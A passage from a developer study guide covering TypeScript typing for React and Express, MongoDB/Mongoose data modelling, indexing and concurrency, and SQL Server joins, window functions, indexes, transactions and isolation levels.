> 💡 Many teams prefer **string-literal unions** or `as const` objects over enums: simpler, no generated code. Numeric enums are risky (`Status.X = 5` accepts any number in older TS).

### Optional, readonly & other modifiers

```ts
interface Config {
  readonly apiUrl: string;  // can't reassign after creation
  timeout?: number;         // number | undefined
}

const arr: readonly number[] = [1, 2];
arr.push(3); // ❌

user?.address?.city;        // optional chaining (runtime)
user!.name;                 // non-null assertion: "trust me" (use rarely)
const x = value as string;  // type assertion: no runtime check!
```

### TypeScript with React ⚛️

```tsx
type ButtonProps = {
  label: string;
  variant?: 'primary' | 'secondary';
  onClick: (e: React.MouseEvent<HTMLButtonElement>) => void;
  children?: React.ReactNode;
};

function Button({ label, variant = 'primary', onClick }: ButtonProps) {
  return <button className={variant} onClick={onClick}>{label}</button>;
}

const [user, setUser] = useState<User | null>(null);   // give a type when the initial value isn't enough
const [items, setItems] = useState<Item[]>([]);
const inputRef = useRef<HTMLInputElement>(null);

function onChange(e: React.ChangeEvent<HTMLInputElement>) { setText(e.target.value); }
function onSubmit(e: React.FormEvent<HTMLFormElement>) { e.preventDefault(); }

// Generic component
function List<T>({ items, render }: { items: T[]; render: (item: T) => React.ReactNode }) {
  return <ul>{items.map(render)}</ul>;
}
```

### Typing API responses 🌐

```ts
interface Product { id: number; title: string; price: number }

async function getProducts(): Promise<Product[]> {
  const res = await fetch('/api/products');
  if (!res.ok) throw new Error(`HTTP ${res.status}`);
  return res.json() as Promise<Product[]>;  // ⚠️ just a promise to the compiler, not a check
}
```

**Safer: validate at runtime and infer the type from the schema (zod)**

```ts
import { z } from 'zod';

const ProductSchema = z.object({ id: z.number(), title: z.string(), price: z.number() });
type Product = z.infer<typeof ProductSchema>;          // one source of truth

const products = z.array(ProductSchema).parse(await res.json()); // throws if the API changed
```

### Typing Express requests & responses 🚂

```ts
import { Request, Response, NextFunction } from 'express';

type Params = { id: string };
type Body = { name: string; email: string };
type Query = { page?: string };

app.post('/users/:id',
  (req: Request<Params, {}, Body, Query>, res: Response<ApiResponse<User>>) => {
    req.params.id;     // string
    req.body.email;    // string
    res.json({ success: true, data: user });
  });

// Add `user` to every Request (declaration merging)
declare global {
  namespace Express {
    interface Request { user?: { id: string; role: 'admin' | 'user' } }
  }
}

export function auth(req: Request, res: Response, next: NextFunction) {
  req.user = { id: '42', role: 'admin' }; // ✅ typed
  next();
}
```

### `tsconfig.json` essentials ⚙️

```json
{
  "compilerOptions": {
    "target": "ES2022",              // JS version to output
    "module": "NodeNext",            // module system (ESNext for bundlers)
    "moduleResolution": "NodeNext",
    "strict": true,                  // ⭐ turns on all strict checks (strictNullChecks, noImplicitAny...)
    "outDir": "dist",
    "rootDir": "src",
    "esModuleInterop": true,         // nicer imports of CommonJS packages
    "skipLibCheck": true,            // faster builds
    "noUncheckedIndexedAccess": true,// arr[i] is T | undefined
    "jsx": "react-jsx",              // for React
    "baseUrl": ".",
    "paths": { "@/*": ["src/*"] }    // import aliases
  },
  "include": ["src"]
}
```

> 💡 Always use `"strict": true` in new projects. `strictNullChecks` alone prevents a huge class of "cannot read property of undefined" bugs.

### ✅ Key takeaways

- TS checks types at **compile time** only. Validate external data at runtime (zod).
- `interface` for object contracts, `type` for unions/combos.
- Prefer `unknown` over `any`; use `never` for exhaustive checks.
- Generics keep code reusable **and** typed.
- `Partial`, `Pick`, `Omit`, `Record` are the utility types you'll use daily.
- Turn on `strict`.

[⬆ Back to contents](#-contents)

---

# Part 9: Databases

## 22. MongoDB & Mongoose

> **In one line:** MongoDB stores **JSON-like documents** in collections. It's fast when you **design for your queries** and **index the fields you search on**.

🧪 **Practice:** `21-mongodb/`  ·  📌 **Why here:** APIs need a database. Race conditions and duplicates connect back to idempotency.

### SQL vs NoSQL 🆚

| | SQL (SQL Server, PostgreSQL, MySQL) | NoSQL: MongoDB (document) |
|---|---|---|
| Data model | tables, rows, fixed columns | collections of flexible **documents** |
| Schema | strict, defined upfront | flexible (enforce with Mongoose / schema validation) |
| Relationships | **JOINs**, foreign keys | **embed** or reference (`$lookup`) |
| Transactions | ACID, mature | ACID multi-document since 4.0 (use sparingly) |
| Scaling | mostly **vertical** (+ read replicas) | **horizontal** built in (sharding) |
| Best for | financial data, complex relations, reporting | changing schemas, nested data, high write volume, catalogs, content, logs |

> 🗣️ **When to choose:** "SQL when data is highly relational and consistency is critical: payments, orders, accounting. MongoDB when the data is document-shaped, the schema changes often, or I need easy horizontal scale: product catalogs, user profiles, content, events. Many systems use both."

Other NoSQL types: **key-value** (Redis), **wide-column** (Cassandra), **graph** (Neo4j), **search** (Elasticsearch).

### Documents, collections & BSON 📄

```
Database  →  Collections (≈ tables)  →  Documents (≈ rows)
```

```js
{
  _id: ObjectId("665f..."),       // unique; 12 bytes: timestamp + random + counter
  name: "Raaz",
  email: "r@x.com",
  skills: ["node", "react"],      // arrays
  address: { city: "Delhi" },     // nested objects
  createdAt: ISODate("2026-01-01")
}
```

- Stored as **BSON** (binary JSON) → extra types: `ObjectId`, `Date`, `Decimal128`, `Int64`.
- Max document size: **16 MB**.

### Mongoose: schema & model 🦫

```js
const userSchema = new mongoose.Schema(
  {
    name:  { type: String, required: true, trim: true },
    email: { type: String, required: true, unique: true, lowercase: true },
    password: { type: String, required: true, select: false },  // excluded from queries by default
    role:  { type: String, enum: ['user', 'admin'], default: 'user' },
    age:   { type: Number, min: 0 },
    courses: [{ type: mongoose.Schema.Types.ObjectId, ref: 'Course' }],
  },
  { timestamps: true }   // adds createdAt, updatedAt
);

userSchema.pre('save', async function () {           // middleware (hook)
  if (this.isModified('password')) this.password = await bcrypt.hash(this.password, 12);
});
userSchema.methods.checkPassword = function (pw) { return bcrypt.compare(pw, this.password); };
userSchema.virtual('isAdult').get(function () { return this.age >= 18; });

const User = mongoose.model('User', userSchema);
```

#### Mongoose vs native driver

| | Mongoose (ODM) | Native `mongodb` driver |
|---|---|---|
| Schema, validation | ✅ | ❌ (or DB-level `$jsonSchema`) |
| Middleware, virtuals, `populate` | ✅ | ❌ |
| Speed | slight overhead (use `.lean()`) | fastest |
| Use | most apps | performance-critical paths, simple scripts |

### CRUD 🛠️

```js
// Create
await User.create({ name: 'A', email: 'a@x.com', password: 'x' });
await User.insertMany([...]);

// Read
await User.find({ role: 'admin', age: { $gte: 18 } }).select('name email').sort({ createdAt: -1 }).limit(10);
await User.findOne({ email });        // first match or null
await User.findById(id);              // by _id (shortcut for findOne({_id: id}))

// Update
await User.updateOne({ _id: id }, { $set: { name: 'B' } });
await User.findByIdAndUpdate(id, { $inc: { loginCount: 1 } }, { new: true, runValidators: true });
await User.updateMany({ role: 'guest' }, { $set: { active: false } });

// Delete
await User.deleteOne({ _id: id });
await User.findByIdAndDelete(id);
```

| Operators | |
|---|---|
| Comparison | `$eq $ne $gt $gte $lt $lte $in $nin` |
| Logical | `$and $or $not $nor` |
| Elements/arrays | `$exists $type $elemMatch $size $all` |
| Update | `$set $unset $inc $push $addToSet $pull $pop $rename` |

| `find` | `findOne` | `findById` |
|---|---|---|
| returns an **array** (cursor), `[]` if none | first matching doc or `null` | `findOne({ _id })`, casts the string id |

> 💡 `.lean()` returns plain JS objects instead of Mongoose documents → **much faster** for read-only APIs.
>
> ⚠️ `findByIdAndUpdate` skips validators unless you pass `runValidators: true`, and returns the **old** doc unless `new: true`.

### `populate` 🔗

```js
const courseSchema = new Schema({ title: String, teacher: { type: Schema.Types.ObjectId, ref: 'User' } });

await Course.find().populate('teacher', 'name email');
// teacher: ObjectId  →  teacher: { _id, name, email }
```

> ⚠️ `populate` runs **an extra query** (not a real JOIN). Populating inside loops = **N+1**. For heavy reporting use `$lookup` in aggregation, or embed.

### Embedding vs referencing 🧱

```js
// EMBED: data lives inside the parent
{ _id: 1, title: 'Post', comments: [{ user: 'A', text: 'Nice' }] }

// REFERENCE: store the id, fetch separately
{ _id: 1, title: 'Post', author: ObjectId('...') }
```

| Embed when | Reference when |
|---|---|
| **one-to-few** (addresses, a few phone numbers) | **one-to-many / many-to-many** that grow without limit (comments, orders, logs) |
| always read together | data is read/updated **independently** |
| child doesn't make sense alone | the child is **shared** (one teacher, many courses) |
| data rarely changes | would exceed **16 MB** or grow unbounded |

> 🧠 **Rule:** "Data that is accessed together should be stored together." Design around the **queries**, not around normalisation. A hybrid is common: reference the author but embed a snapshot `{ authorId, authorName }`.

### Indexes 📇

Without an index, MongoDB scans **every document** (`COLLSCAN`). An index is a sorted structure (**B-tree**) of field values → pointers to documents (`IXSCAN`).

```js
userSchema.index({ email: 1 }, { unique: true });          // single field, unique
orderSchema.index({ userId: 1, createdAt: -1 });            // compound
sessionSchema.index({ createdAt: 1 }, { expireAfterSeconds: 3600 }); // TTL: auto-delete after 1h
productSchema.index({ title: 'text', description: 'text' });         // text search
userSchema.index({ phone: 1 }, { unique: true, partialFilterExpression: { phone: { $exists: true } } });
```

| Index type | Use |
|---|---|
| Single field | lookups on one field |
| **Compound** | queries/sorts on several fields |
| **Unique** | no duplicates (email, order reference) |
| **TTL** | auto-expire docs (sessions, OTPs, logs) |
| Text | keyword search |
| Multikey | automatically created on array fields |
| Partial / sparse | index only some documents |
| 2dsphere | geo queries |

| ✅ Indexes help | ❌ Indexes cost |
|---|---|
| fast reads, sorts, uniqueness | **slower writes** (every insert/update updates each index) |
| | RAM and disk space |

> ⚠️ Don't index everything. Index fields used in **filters, sorts and joins** of **frequent** queries.

### Compound indexes & the ESR rule 🧭

```js
orderSchema.index({ status: 1, createdAt: -1, amount: 1 });
```

**Prefix rule:** this index supports queries on
- ✅ `{ status }`
- ✅ `{ status, createdAt }`
- ✅ `{ status, createdAt, amount }`
- ❌ `{ createdAt }` alone, ❌ `{ amount }` alone (they skip the first field)

**ESR rule: order the fields as Equality → Sort → Range.**

```js
// Query: status = 'paid', amount > 1000, sorted by newest
Order.find({ status: 'paid', amount: { $gt: 1000 } }).sort({ createdAt: -1 });

// ✅ best index:   { status: 1, createdAt: -1, amount: 1 }
//                   Equality   Sort           Range
```

**Covered query:** all fields in the filter **and** the projection are in the index → MongoDB never reads the documents (fastest).

### `explain()`: read the execution plan 🔬

```js
await Order.find({ status: 'paid' }).sort({ createdAt: -1 }).explain('executionStats');
```

| Look at | Good | Bad |
|---|---|---|
| `winningPlan.stage` | `IXSCAN` | `COLLSCAN` (full scan) |
| `totalDocsExamined` vs `nReturned` | close to each other | examined 1,000,000, returned 10 |
| `SORT` stage | absent (index provides order) | in-memory sort (slow, 100 MB limit) |
| `executionTimeMillis` | low | high |

### Optimising a slow MongoDB query 🐢 → 🚀

> 🗣️ "First I find it: the **profiler** or Atlas **slow query logs**. Then I run **`explain('executionStats')`**. If it's a COLLSCAN, or docs examined is much higher than docs returned, I add a **compound index following ESR**. Then I reduce what's returned: **projection**, **`.lean()`**, **pagination** (cursor-based for deep pages), **avoid `$regex` without a prefix**, avoid N+1 `populate`, and put **`$match` first** in aggregations. If the data model is the issue, I **embed** data that's read together, or keep a precomputed/denormalised field. For read-heavy hot data, I add **Redis caching**."

| Anti-pattern | Fix |
|---|---|
| no index on filter/sort fields | compound index (ESR) |
| `find()` returning whole documents | `.select('name email')` |
| `skip(100000)` | cursor pagination `{ _id: { $gt: lastId } }` |
| `/abc/i` regex anywhere in string | text index, Atlas Search, or prefix `^abc` |
| `$where`, JS in queries | normal operators |
| huge arrays inside documents | reference instead |
| `populate` in loops | `$in` batch or `$lookup` |
| `countDocuments` on every page | cache it, or `estimatedDocumentCount` |

### Aggregation pipeline 🏭

Documents flow through **stages**, like an assembly line. Each stage transforms the stream.

```
collection → $match → $group → $sort → $project → result
```

```js
// Total revenue per category for paid orders in 2026, top 5
await Order.aggregate([
  { $match: { status: 'paid', createdAt: { $gte: new Date('2026-01-01') } } }, // filter FIRST (uses indexes)
  { $unwind: '$items' },                                                      // one doc per array item
  { $group: {
      _id: '$items.category',
      revenue: { $sum: { $multiply: ['$items.price', '$items.qty'] } },
      orders: { $sum: 1 },
      avgPrice: { $avg: '$items.price' },
  } },
  { $sort: { revenue: -1 } },
  { $limit: 5 },
  { $project: { _id: 0, category: '$_id', revenue: 1, orders: 1 } },
]);
```

| Stage | SQL equivalent | Does |
|---|---|---|
| `$match` | `WHERE` | filter |
| `$group` | `GROUP BY` | aggregate with `$sum $avg $min $max $push $addToSet` |
| `$project` / `$addFields` | `SELECT` | shape / compute fields |
| `$sort`, `$limit`, `$skip` | `ORDER BY`, `LIMIT`, `OFFSET` | |
| **`$lookup`** | `LEFT JOIN` | join another collection |
| `$unwind` | | split an array into separate docs |
| `$facet` | | several pipelines at once (data + total count) |
| `$count` | `COUNT(*)` | |

```js
// $lookup: orders with user details
{ $lookup: { from: 'users', localField: 'userId', foreignField: '_id', as: 'user' } },
{ $unwind: '$user' },

// $facet: page of data + total in one query
{ $facet: {
    data: [{ $skip: 20 }, { $limit: 10 }],
    total: [{ $count: 'count' }],
} }
```

> 💡 Put `$match` and `$sort` **early** so they can use indexes, and `$project` away fields you don't need.

### Atomic operations & race conditions ⚛️

A **single-document** update in MongoDB is **atomic**. Use update operators instead of read-modify-write.

```js
// ❌ RACE: two requests read stock=1, both write stock=0 → sold twice
const p = await Product.findById(id);
if (p.stock > 0) { p.stock -= 1; await p.save(); }

// ✅ ATOMIC: condition + update in one operation
const updated = await Product.findOneAndUpdate(
  { _id: id, stock: { $gt: 0 } },      // only if in stock
  { $inc: { stock: -1 } },
  { new: true }
);
if (!updated) throw new AppError('Out of stock', 409);
```

#### Ways to prevent race conditions

| Technique | How |
|---|---|
| **Atomic conditional update** ⭐ | `findOneAndUpdate({ ..., condition }, { $inc })` |
| **Optimistic concurrency** | version field: update only if the version hasn't changed |
| **Unique index** | DB rejects the duplicate (duplicate key error `11000`) |
| **Transactions** | multi-document changes all-or-nothing |
| Distributed lock | Redis `SET lock NX EX` for cross-service critical sections |
| Queue | process updates for one key one at a time |

#### Optimistic concurrency

```js
// Each doc has `version`. Update succeeds only if nobody else changed it.
const res = await Doc.updateOne({ _id: id, version: 5 }, { $set: { title }, $inc: { version: 1 } });
if (res.modifiedCount === 0) throw new AppError('Modified by someone else, reload', 409);

// Mongoose built in: new Schema({...}, { optimisticConcurrency: true }) uses __v on save()
```

| Optimistic | Pessimistic |
|---|---|
| assume no conflict, **check at write**, retry if conflict | **lock first**, others wait |
| great when conflicts are rare | when conflicts are frequent |

#### Handling duplicate records

```js
try {
  await User.create({ email });
} catch (e) {
  if (e.code === 11000) throw new AppError('Email already exists', 409);
  throw e;
}
// Upsert: create if not exists, otherwise update (atomic)
await User.updateOne({ email }, { $setOnInsert: { email, name } }, { upsert: true });
```

> ⚠️ "Check then insert" (`if (!exists) create`) is a race. The **unique index** is the real guarantee.

### Transactions 💳

Multi-document ACID transactions (needs a **replica set**).

```js
const session = await mongoose.startSession();
try {
  await session.withTransaction(async () => {
    await Account.updateOne({ _id: from, balance: { $gte: amt } }, { $inc: { balance: -amt } }, { session });
    await Account.updateOne({ _id: to }, { $inc: { balance: amt } }, { session });
    await Transfer.create([{ from, to, amt }], { session });
  });   // commits, or aborts and retries on transient errors
} finally {
  await session.endSession();
}
```

> 💡 Transactions are slower and hold locks. Prefer a **good schema** (embed so a change touches one document, which is already atomic) and use transactions only where truly needed: money, inventory + order.

### Replica sets 🪞 (replication)

```
        writes
App ───────────▶ PRIMARY ──oplog──▶ SECONDARY 1
   ◀── reads ───┘          └──────▶ SECONDARY 2
```

| Concept | Meaning |
|---|---|
| Replica set | 1 **primary** (takes writes) + secondaries (copies) |
| Oplog | log of changes that secondaries replay |
| **Automatic failover** | primary dies → secondaries **elect** a new primary (seconds) |
| Read preference | `primary` (default), `secondaryPreferred` (scale reads, may be slightly stale) |
| Write concern | `w: 'majority'` → acknowledged only when most nodes have it (durable) |

Purpose: **high availability**, data redundancy, read scaling, backups. Odd number of voting members (3) to win elections.

### Sharding 🧩

Splitting **one collection across many servers** (shards) when it's too big for one machine.

```
            ┌─────────┐
App ──────▶ │ mongos  │ (router)  ←── config servers (which chunk lives where)
            └──┬──┬──┬┘
               ▼  ▼  ▼
          Shard A  Shard B  Shard C   (each shard is itself a replica set)
          userId   userId   userId
          A–H      I–P      Q–Z
```

| Shard key choice | |
|---|---|
| ✅ **high cardinality**, even distribution, used in most queries | `userId`, hashed `_id` |
| ❌ monotonically increasing (`createdAt`, default ObjectId) with ranged sharding | all inserts hit **one** shard (hotspot) |
| ❌ low cardinality (`country`, `status`) | uneven, "jumbo" chunks |

| Ranged | Hashed |
|---|---|
| good for range queries | even writes, but range queries hit all shards |

> 🧠 **Replication = copies** (availability). **Sharding = splitting** (scale). Production clusters use both.

### Schema validation, pagination & connection pooling

```js
// DB-level validation (works even without Mongoose)
db.createCollection('users', { validator: { $jsonSchema: {
  bsonType: 'object', required: ['email'],
  properties: { email: { bsonType: 'string', pattern: '^.+@.+$' } },
} } });

// Cursor pagination (fast at any depth)
const items = await Post.find(lastId ? { _id: { $lt: lastId } } : {}).sort({ _id: -1 }).limit(20);
const nextCursor = items.at(-1)?._id;

// Connection pool: reuse connections instead of opening one per request
mongoose.connect(process.env.MONGO_URI, { maxPoolSize: 20, serverSelectionTimeoutMS: 5000 });
```

> ⚠️ Connect **once** at startup and reuse the connection. In serverless (Lambda), cache the connection outside the handler.

### ✅ Key takeaways

- Design for **queries**: embed what's read together, reference what grows or is shared.
- Index filter/sort fields; compound indexes follow **Equality → Sort → Range** and the prefix rule.
- `explain('executionStats')`: want IXSCAN and docsExamined ≈ nReturned.
- Aggregation: `$match` first; `$lookup` = join; `$group` = GROUP BY.
- Race conditions → **atomic conditional updates**, unique indexes, optimistic versioning, transactions.
- Replication = availability; sharding = horizontal scale.

[⬆ Back to contents](#-contents)

---

## 23. SQL & Database Concepts

> **In one line:** relational databases store data in **related tables**, guarantee **ACID** transactions, and are fast when **indexes match your queries**. Examples use **SQL Server** syntax.

🧪 **Practice:** `22-sql/`  ·  📌 **Why here:** Compare with MongoDB: joins, ACID, isolation and indexes (SQL Server syntax).

### Keys 🔑

| Key | Meaning |
|---|---|
| **Primary key** | uniquely identifies a row; **unique + not null**; one per table |
| **Foreign key** | column pointing to another table's primary key → enforces valid relationships (**referential integrity**) |
| Unique key | unique, allows one NULL (in SQL Server) |
| Composite key | primary key made of several columns |
| Candidate key | any column(s) that could be the primary key |
| Surrogate vs natural | `Id INT IDENTITY` vs a real-world value like email |

```sql
CREATE TABLE Employees (
  Id INT IDENTITY(1,1) PRIMARY KEY,
  Name NVARCHAR(100) NOT NULL,
  Salary DECIMAL(10,2),
  DeptId INT FOREIGN KEY REFERENCES Departments(Id) ON DELETE SET NULL,
  ManagerId INT NULL REFERENCES Employees(Id)
);
```

### Joins 🔗

```
INNER JOIN       LEFT JOIN        RIGHT JOIN       FULL OUTER JOIN
   ┌─┬─┐           ┌─┬─┐            ┌─┬─┐            ┌─┬─┐
  (A│█│B)         (█│█│B)          (A│█│█)          (█│█│█)
   └─┴─┘           └─┴─┘            └─┴─┘            └─┴─┘
 only matches   all of A +       all of B +       everything,
                matches (NULLs)  matches          NULLs where no match
```

```sql
-- INNER: employees that have a department
SELECT e.Name, d.Name AS Dept
FROM Employees e
INNER JOIN Departments d ON d.Id = e.DeptId;

-- LEFT: all employees, Dept is NULL if none
SELECT e.Name, d.Name FROM Employees e LEFT JOIN Departments d ON d.Id = e.DeptId;

-- Departments with NO employees (anti-join)
SELECT d.Name FROM Departments d
LEFT JOIN Employees e ON e.DeptId = d.Id
WHERE e.Id IS NULL;

-- SELF JOIN: employee with their manager
SELECT e.Name AS Employee, m.Name AS Manager
FROM Employees e LEFT JOIN Employees m ON m.Id = e.ManagerId;

-- CROSS JOIN: every combination (A rows × B rows)
```

### GROUP BY & HAVING 📊

```sql
SELECT DeptId, COUNT(*) AS Headcount, AVG(Salary) AS AvgSalary
FROM Employees
WHERE Salary > 20000          -- filters ROWS (before grouping)
GROUP BY DeptId
HAVING COUNT(*) > 5           -- filters GROUPS (after grouping)
ORDER BY AvgSalary DESC;
```

| `WHERE` | `HAVING` |
|---|---|
| before grouping, on rows | after grouping, on groups |
| can't use aggregates | used with aggregates (`COUNT`, `SUM`) |

**Logical order of execution** (why you can't use a SELECT alias in WHERE):

```
FROM → JOIN → WHERE → GROUP BY → HAVING → SELECT → DISTINCT → ORDER BY → OFFSET/TOP
```

### Subqueries & CTEs 🧱

```sql
-- Subquery: employees earning above the company average
SELECT Name, Salary FROM Employees
WHERE Salary > (SELECT AVG(Salary) FROM Employees);

-- Correlated subquery: above THEIR department's average (runs per row)
SELECT e.Name FROM Employees e
WHERE e.Salary > (SELECT AVG(Salary) FROM Employees WHERE DeptId = e.DeptId);

-- EXISTS: usually efficient for "has any"
SELECT d.Name FROM Departments d
WHERE EXISTS (SELECT 1 FROM Employees e WHERE e.DeptId = d.Id);
```

**CTE (Common Table Expression)**: a named temporary result, readable and reusable within one query.

```sql
WITH DeptAvg AS (
  SELECT DeptId, AVG(Salary) AS AvgSal FROM Employees GROUP BY DeptId
)
SELECT e.Name, e.Salary, da.AvgSal
FROM Employees e JOIN DeptAvg da ON da.DeptId = e.DeptId
WHERE e.Salary > da.AvgSal;

-- Recursive CTE: the org chart under manager 1
WITH Org AS (
  SELECT Id, Name, ManagerId, 0 AS Level FROM Employees WHERE Id = 1
  UNION ALL
  SELECT e.Id, e.Name, e.ManagerId, o.Level + 1
  FROM Employees e JOIN Org o ON e.ManagerId = o.Id
)
SELECT * FROM Org;
```

### Window functions 🪟

Like `GROUP BY`, but **rows are kept**. Each row gets a value computed over a "window" of related rows.

```sql
SELECT Name, DeptId, Salary,
  ROW_NUMBER() OVER (PARTITION BY DeptId ORDER BY Salary DESC) AS RowNum,
  RANK()       OVER (PARTITION BY DeptId ORDER BY Salary DESC) AS Rnk,
  DENSE_RANK() OVER (PARTITION BY DeptId ORDER BY Salary DESC) AS DenseRnk,
  SUM(Salary)  OVER (PARTITION BY DeptId) AS DeptTotal,
  SUM(Salary)  OVER (ORDER BY Id ROWS UNBOUNDED PRECEDING) AS RunningTotal,
  LAG(Salary)  OVER (ORDER BY Id) AS PrevSalary
FROM Employees;
```

#### ROW_NUMBER vs RANK vs DENSE_RANK

| Salary | ROW_NUMBER | RANK | DENSE_RANK |
|---|---|---|---|
| 900 | 1 | 1 | 1 |
| 800 | 2 | 2 | 2 |
| 800 | 3 | **2** | **2** |
| 700 | 4 | **4** (skips 3) | **3** (no gap) |

- `ROW_NUMBER`: always unique (ties broken arbitrarily). Use for pagination, deduplication.
- `RANK`: ties share a rank, then **gaps**.
- `DENSE_RANK`: ties share a rank, **no gaps** → use for "Nth highest".

### Second-highest & Nth-highest salary 🥈 (very common)

```sql
-- 2nd highest: simple
SELECT MAX(Salary) FROM Employees WHERE Salary < (SELECT MAX(Salary) FROM Employees);

-- Nth highest (handles ties): DENSE_RANK ⭐
WITH Ranked AS (
  SELECT Salary, DENSE_RANK() OVER (ORDER BY Salary DESC) AS Rnk FROM Employees
)
SELECT DISTINCT Salary FROM Ranked WHERE Rnk = 3;   -- N = 3

-- Nth highest with OFFSET/FETCH
SELECT DISTINCT Salary FROM Employees
ORDER BY Salary DESC
OFFSET 2 ROWS FETCH NEXT 1 ROWS ONLY;               -- skip N-1

-- Highest salary IN EACH department
WITH R AS (
  SELECT *, DENSE_RANK() OVER (PARTITION BY DeptId ORDER BY Salary DESC) AS Rnk FROM Employees
)
SELECT * FROM R WHERE Rnk = 1;

-- Find duplicates
SELECT Email, COUNT(*) FROM Users GROUP BY Email HAVING COUNT(*) > 1;

-- Delete duplicates, keep one
WITH D AS (SELECT *, ROW_NUMBER() OVER (PARTITION BY Email ORDER BY Id) AS rn FROM Users)
DELETE FROM D WHERE rn > 1;
```

### Indexes: clustered vs non-clustered 📇

An index is a **B-tree** that lets the DB find rows without scanning the whole table.

| | Clustered | Non-clustered |
|---|---|---|
| What it is | **the table itself**, physically sorted by the key | a **separate** structure: key + pointer to the row |
| How many | **one** per table | many (up to 999) |
| Default | the PRIMARY KEY | |
| Analogy | a dictionary (the words ARE in order) | the index at the back of a book |

```sql
CREATE NONCLUSTERED INDEX IX_Orders_Customer_Date
ON Orders (CustomerId, OrderDate DESC)
INCLUDE (TotalAmount);           -- covering index: query never touches the table

CREATE UNIQUE INDEX UX_Users_Email ON Users(Email);
CREATE INDEX IX_Active ON Users(Email) WHERE IsActive = 1;   -- filtered index
```

| Term | Meaning |
|---|---|
| **Covering index** | contains every column the query needs → no **key lookup** |
| Composite index | several columns; **leftmost prefix** rule: `(A, B)` helps `WHERE A` and `WHERE A AND B`, not `WHERE B` |
| **Index seek** ✅ | jumps straight to rows |
| **Index / table scan** ❌ | reads everything |
| **Key lookup** | found in non-clustered index, then fetches the rest from the clustered index (costly in loops) |

**Indexes don't help (non-SARGable queries):**

```sql
WHERE YEAR(OrderDate) = 2026          -- ❌ function on the column
WHERE OrderDate >= '2026-01-01' AND OrderDate < '2027-01-01'  -- ✅

WHERE Name LIKE '%raj'                -- ❌ leading wildcard
WHERE Name LIKE 'raj%'                -- ✅
WHERE CAST(Phone AS INT) = 98...      -- ❌ implicit/explicit conversion
```

> Trade-off: indexes speed up reads but **slow down INSERT/UPDATE/DELETE** and use space.

### Normalisation 🧹

Organise tables to **remove duplicate data** and update anomalies.

| Form | Rule | Violation example |
|---|---|---|
| **1NF** | atomic values, no repeating groups | `Phones = '98.., 97..'` in one column |
| **2NF** | 1NF + every non-key column depends on the **whole** key | in `(OrderId, ProductId) → ProductName`, the name depends only on ProductId |
| **3NF** | 2NF + no column depends on another **non-key** column | `Employees(DeptId, DeptName)`: DeptName depends on DeptId |
| BCNF | stricter 3NF | |

**Denormalisation:** intentionally duplicating data (e.g. storing `TotalAmount`) for **read speed**: reporting, dashboards. Trade-off: must keep copies in sync.

### Transactions & ACID 💳

```sql
BEGIN TRY
  BEGIN TRANSACTION;
    UPDATE Accounts SET Balance = Balance - 500 WHERE Id = 1 AND Balance >= 500;
    IF @@ROWCOUNT = 0 THROW 50001, 'Insufficient funds', 1;
    UPDATE Accounts SET Balance = Balance + 500 WHERE Id = 2;
  COMMIT;
END TRY
BEGIN CATCH
  IF @@TRANCOUNT > 0 ROLLBACK;
  THROW;
END CATCH;
```

| ACID | Meaning | Example |
|---|---|---|
| **Atomicity** | all or nothing | debit and credit both happen, or neither |
| **Consistency** | rules/constraints always hold | balance never negative, FKs valid |
| **Isolation** | concurrent transactions don't see each other's half-done work | |
| **Durability** | committed = survives a crash | written to the transaction log |

### Isolation levels & concurrency problems 🔒

| Problem | What happens |
|---|---|
| **Dirty read** | reading data another transaction hasn't committed (may roll back) |
| **Non-repeatable read** | same row read twice gives different values (someone updated it) |
| **Phantom read** | same query twice returns **new rows** (someone inserted) |
| **Lost update** | two transactions read-modify-write; one overwrites the other |

| Level | Dirty | Non-repeatable | Phantom | Notes |
|---|---|---|---|---|
| READ UNCOMMITTED (`NOLOCK`) | ❌ possible | possible | possible | fastest, unsafe |
| **READ COMMITTED** (SQL Server default) | ✅ prevented | possible | possible | |
| REPEATABLE READ | ✅ | ✅ | possible | |
| SERIALIZABLE | ✅ | ✅ | ✅ | safest, most blocking |
| SNAPSHOT | ✅ | ✅ | ✅ | uses row versions (tempdb), readers don't block writers |

```sql
SET TRANSACTION ISOLATION LEVEL SNAPSHOT;
-- Prevent lost updates: lock the row while reading it
SELECT Stock FROM Products WITH (UPDLOCK, ROWLOCK) WHERE Id = 5;
-- or do it atomically
UPDATE Products SET Stock = Stock - 1 WHERE Id = 5 AND Stock > 0;
```

> ⚠️ `WITH (NOLOCK)` is common in legacy SQL Server code but can return dirty, duplicated or missing rows. Mention **RCSI / SNAPSHOT** as the better fix for read/write blocking.

### Deadlocks 💀

Two transactions each hold a lock the other needs:

```
T1: locks Orders   → wants Customers
T2: locks Customers → wants Orders       → SQL Server kills one (the "victim", error 1205)
```

| Prevention |
|---|
| access tables in the **same order** everywhere |
| keep transactions **short**; no user input or API calls inside them |
| proper indexes (fewer rows locked, fewer scans) |
| use SNAPSHOT / RCSI for reads |
| **retry** the victim transaction in application code |

Find them: SQL Server **Extended Events** `system_health` session (deadlock graph).

### Stored procedures, views & functions 📜

```sql
CREATE PROCEDURE dbo.GetOrdersByCustomer
  @CustomerId INT, @Page INT = 1, @PageSize INT = 20
AS
BEGIN
  SET NOCOUNT ON;
  SELECT Id, OrderDate, TotalAmount
  FROM Orders WHERE CustomerId = @CustomerId
  ORDER BY OrderDate DESC
  OFFSET (@Page - 1) * @PageSize ROWS FETCH NEXT @PageSize ROWS ONLY;
END;

EXEC dbo.GetOrdersByCustomer @CustomerId = 7, @Page = 2;
```

| | Stored procedure | Function | View |
|---|---|---|---|
| Returns | result sets, output params | a value or table | a virtual table |
| Can modify data | ✅ | ❌ | (through simple views) |
| Use in SELECT | ❌ | ✅ | ✅ |
| Benefits | cached plan, security (grant EXEC only), less network traffic | reusable logic | simplify complex queries, hide columns |

Calling from Node (`mssql` package), **parameterised**:

```js
const result = await pool.request()
  .input('CustomerId', sql.Int, customerId)
  .execute('dbo.GetOrdersByCustomer');
```

> ⚠️ **Parameter sniffing:** a cached plan built for one parameter value can be terrible for another. Fixes: `OPTION (RECOMPILE)`, `OPTIMIZE FOR`, better indexes.

### Query execution plans & optimisation 🔬

**Read the plan:** SSMS → "Include Actual Execution Plan" (Ctrl+M), and `SET STATISTICS IO, TIME ON;`.

| Look for | Means |
|---|---|
| **Table/Clustered Index Scan** on a big table | missing or unusable index |
| **Key Lookup** with many rows | make the index **covering** (`INCLUDE`) |
| Estimated vs actual rows very different | stale **statistics** → `UPDATE STATISTICS` |
| Sort / Hash Match with spills to tempdb | memory pressure, missing index for ORDER BY / JOIN |
| Thick arrows | lots of rows moving between operators |
| High **logical reads** (STATISTICS IO) | the real cost indicator |

